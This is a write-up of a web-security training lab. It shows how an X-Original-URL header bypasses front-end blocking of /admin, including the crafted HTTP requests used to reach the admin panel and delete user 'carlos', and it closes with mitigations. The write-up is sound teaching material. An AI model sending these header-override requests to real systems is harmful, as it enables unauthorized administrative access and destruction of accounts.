# Lab: URL-based access control can be circumvented

## Lab Description

This lab contains an unauthenticated admin panel at `/admin`. However, a front-end system blocks direct external access to this path.

The back-end application supports the `X-Original-URL` HTTP header, which can be used to bypass the URL-based access restriction.

**Objective:** Access the admin panel and delete the user `carlos`.


## Step 1: Inspecting the Admin Panel Access Restriction

I navigated directly to `/admin` to inspect the application's access control behavior.

The server returned the following response:

```http
HTTP/2 403 Forbidden
Content-Type: application/json; charset=utf-8

"Access denied"
```

This confirmed that direct requests to the `/admin` path were blocked.

**Screenshot:**

![Direct access denied](images/01_admin_access_denied.png)


## Step 2: Bypassing the URL-Based Access Control

After the direct request to `/admin` was blocked, I modified the request path and added the `X-Original-URL` header.

```http
GET / HTTP/2
Host: <LAB-HOST>
Cookie: session=[REDACTED]
X-Original-URL: /admin
```

The server returned `200 OK` and displayed the admin panel.

The response contained the user list, including `wiener` and `carlos`, along with their corresponding delete links.

This demonstrated that the front-end access control checked the visible request path (`/`), while the back-end application processed the URL specified in `X-Original-URL` (`/admin`).

**Screenshot:**

![Admin panel access through X-Original-URL](images/02_admin_panel_bypass.png)


## Step 3: Identifying the Required Query Parameter

After accessing the admin panel, I identified the delete endpoint for the user `carlos`:

```http
/admin/delete?username=carlos
```

My first attempt was to send the following request:

```http
GET / HTTP/2
X-Original-URL: /admin/delete?username=carlos
```

However, the server returned:

```http
HTTP/2 400 Bad Request

"Missing parameter 'username'"
```

This indicated that the application was not retrieving the query parameter from the `X-Original-URL` value as expected.


## Step 4: Deleting the User Carlos

I moved the `username` parameter to the actual request URL while keeping the endpoint path in the `X-Original-URL` header.

```http
GET /?username=carlos HTTP/2
Host: <LAB-HOST>
Cookie: session=[REDACTED]
X-Original-URL: /admin/delete
```

The server responded with:

```http
HTTP/2 302 Found
Location: /admin
```

The lab status changed to **Solved**, confirming that the user `carlos` had been successfully deleted.

**Screenshot:**

![Lab solved](images/03_lab_solved.png)

![Lab solved](images/03a_lab_solved.png)


## Conclusion

This lab demonstrated a URL-based access control bypass caused by inconsistent URL handling between the front-end and back-end systems.

The front-end security layer blocked direct requests to `/admin`, but the back-end application trusted the `X-Original-URL` header and processed the requested administrative endpoint.

By manipulating this header, I was able to bypass the restriction, access the admin panel, and delete the user `carlos`.

### Key Takeaways

- Access control must be enforced consistently across all application layers.
- Security mechanisms should not rely solely on the visible request path.
- HTTP headers such as `X-Original-URL` must not be blindly trusted.
- Authorization checks must be performed on the actual resource and action being requested.

### Recommended Mitigations

- Enforce authorization checks on the back-end for every sensitive endpoint.
- Normalize and validate URLs consistently across front-end and back-end components.
- Remove or safely handle untrusted URL override headers.
- Restrict administrative operations to properly authenticated and authorized users.